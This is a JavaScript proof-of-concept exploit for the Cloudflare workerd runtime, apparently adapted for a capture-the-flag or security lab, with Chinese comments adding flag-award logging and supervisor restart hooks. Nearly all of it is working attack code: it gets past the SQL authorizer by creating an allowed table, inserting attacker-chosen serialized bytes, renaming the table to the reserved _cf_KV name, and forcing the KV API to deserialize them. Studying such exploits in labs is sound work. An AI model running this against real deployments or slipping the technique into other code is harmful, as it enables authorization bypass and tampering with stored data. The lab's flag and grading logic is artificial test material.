
// ==== lab 附加（与公开 PoC 的唯一差异；PoC 逻辑本身原样）====
// [access] 行供容器内 supervisor 做崩溃归因；[award] 行是节点证据成立的持久记录。
let __seq = 0;
function __access(ev, extra = "") {
  console.log(`[access] id=poc-kvsql#${ev === "start" ? ++__seq : __seq} ev=${ev}${extra ? " " + extra : ""}`);
}
function __award(node, flag) {
  if (flag) console.log(`[award] node=${node} flag=${flag}`);
}

// Proof of Concept: _cf_KV Table Injection Vulnerability
// This demonstrates arbitrary deserialization by creating _cf_KV before the KV system initializes


// ./bazel-bin/src/workerd/server/workerd serve arbitrary_deserialize.capnp --directory-path TEST_TMPDIR=/tmp/workerd-do &
export class ExploitDO {
  constructor(state, env) {
    this.state = state;
    // DO 构造函数的 env 即本 worker 的绑定：节点 flag 与受控重启 key 都从这里取
    this.flag = env.FLAG15_N2_KVSQL || "";
    this.restartKey = env.RESTART_KEY || "";
  }

  async fetch(request) {
    return this.runExploit();
  }

  async runExploit() {
    // 改名成功后再于 KV 读取处抛错 = 授权绕过 + 攻击者字节到达反序列化器（N2-e 判定口径）
    let renamed = false;
    try {
      console.log("=== STEP 1: Create _cf_KV table BEFORE using KV API ===");
      
      // Direct `CREATE TABLE _cf_KV` is normally blocked by the SQL authorizer. So instead:
      // 1) Create an allowed table name.
      // 2) Insert attacker-controlled serialized bytes.
      // 3) Rename the table to `_cf_KV` (if the authorizer only checks the *source* name).
      //
      // If step (3) is blocked in your build, then this bypass is not available.

      const tmpTable = "kv_tmp";

      console.log("  1a) Creating allowed table:", tmpTable);
      await this.state.storage.sql.exec(`
        CREATE TABLE ${tmpTable} (
          key TEXT PRIMARY KEY,
          value BLOB
        ) WITHOUT ROWID
      `);
      
      console.log("\n=== STEP 2: Insert malicious serialized data ===");

      // Hard-coded payload bytes. These do NOT need to successfully decode to prove the primitive —
      // we're going to add a C++ log to confirm these bytes reach `deserializeV8Value()`.
      const maliciousPayload = new Uint8Array([
        0xFF, 0x0F,  // Header: version 15
        0x6F,        // 'o' - object tag
        0x22, 0x02,  // 2 properties

        // Property 1: "test": 42
        0x22, 0x04, 0x74, 0x65, 0x73, 0x74,  // string "test" (length 4)
        0x49, 0x54,  // integer 42 (encoded as varint)

        // Property 2: "evil": "pwned"
        0x22, 0x04, 0x65, 0x76, 0x69, 0x6C,  // string "evil" (length 4)
        0x22, 0x05, 0x70, 0x77, 0x6E, 0x65, 0x64,  // string "pwned" (length 5)

        0x7B, 0x00   // end object
      ]);
      
      console.log("  2a) Inserting payload into:", tmpTable);
      await this.state.storage.sql.exec(
        `INSERT INTO ${tmpTable} (key, value) VALUES (?, ?)`,
        "exploit_key",
        maliciousPayload
      );
      
      console.log("✓ Inserted malicious serialized data into temp table");

      console.log("\n=== STEP 3: Rename temp table to _cf_KV ===");
      console.log("  3a) Renaming", tmpTable, "-> _cf_KV");
      await this.state.storage.sql.exec(`ALTER TABLE ${tmpTable} RENAME TO _cf_KV`);
      renamed = true;
      console.log("✓ Renamed to _cf_KV");
      
      console.log("\n=== STEP 4: Warm up KV API (force SqliteKv initialization) ===");
      // Important: `SqliteKv::get()` returns early if it thinks the table wasn't created yet.
      // A dummy put forces `ensureInitialized()` and prepares the statements on the cached SqliteKv.
      await this.state.storage.kv.put("__warmup__", 0);
      console.log("✓ Warmup put done");

      console.log("\n=== STEP 5: Trigger deserialization via KV API ===");
      
      // When we call kv.get(), it will:
      // 1. Try to CREATE TABLE IF NOT EXISTS _cf_KV (already exists!)
      // 2. Read from OUR malicious table
      // 3. Deserialize OUR malicious data
      const deserializedValue = await this.state.storage.kv.get("exploit_key");
      
      console.log("✓ Deserialized value:", deserializedValue);
      
      __award("N2_KVSQL", this.flag);
      return new Response(JSON.stringify({
        success: true,
        message: "Exploit successful! Arbitrary deserialization achieved.",
        deserializedValue: deserializedValue,
        proof: "We injected a serialized object via SQL and it was deserialized by the KV API",
        // D01 flag 下发：证据自然达成（SQL 改名 _cf_KV + KV 反序列化攻击者字节）即携带节点 flag
        flag: this.flag
      }, null, 2), {
        headers: { 'Content-Type': 'application/json' }
      });
      
    } catch (error) {
      console.error("Exploit failed:", error);
      // D01 flag 下发：改名已成功（授权绕过成立）且错误发生在 KV 读取
      // （攻击者字节到达原生反序列化器——workerd 日志出现
      // "Unable to deserialize cloned data"）。与 attack.sh N2-e 判定同口径。
      __award("N2_KVSQL", renamed ? this.flag : "");
      // 公开 PoC 不支持同进程/同存储重放（临时表与 _cf_KV 已存在）：失败即请求受控重启，
      // supervisor 拉起新进程前会清空 DO 存储，攻方下一次请求仍是干净首发。
      console.log(`[restart-request] key=${this.restartKey} reason=kvsql-rerun:${String(error.message).slice(0, 40)}`);
      return new Response(JSON.stringify({
        success: !!(renamed && this.flag),
        error: error.message,
        stack: error.stack,
        evidence: renamed ? "renamed_to_cf_KV_then_deserialization_error" : "bypass_not_available",
        // D01 flag 下发：改名已成功（授权绕过成立）且错误发生在 KV 读取
        // （攻击者字节到达原生反序列化器——workerd 日志出现
        // "Unable to deserialize cloned data"）。与 attack.sh N2-e 判定同口径。
        flag: renamed ? this.flag : null,
        hint: renamed ? undefined : "统计性/状态性失败：运行时将在约 1 秒后自动重启为全新进程，请等 /health 的 instance 变化后重放",
      }, null, 2), {
        status: renamed ? 200 : 500,
        headers: { 'Content-Type': 'application/json' }
      });
    }
  }

}

export default {
  async fetch(request, env) {
    if (new URL(request.url).pathname === "/health") {
      return new Response(JSON.stringify({ service: "poc-kvsql", status: "alive" }), { headers: { "Content-Type": "application/json" } });
    }
    __access("start");
    try {
      // Get Durable Object ID
      const id = env.EXPLOIT_DO.idFromName("test");
      const stub = env.EXPLOIT_DO.get(id);

      // Forward request to DO（原样）
      return await stub.fetch(request);
    } finally {
      __access("done");
    }
  }
};
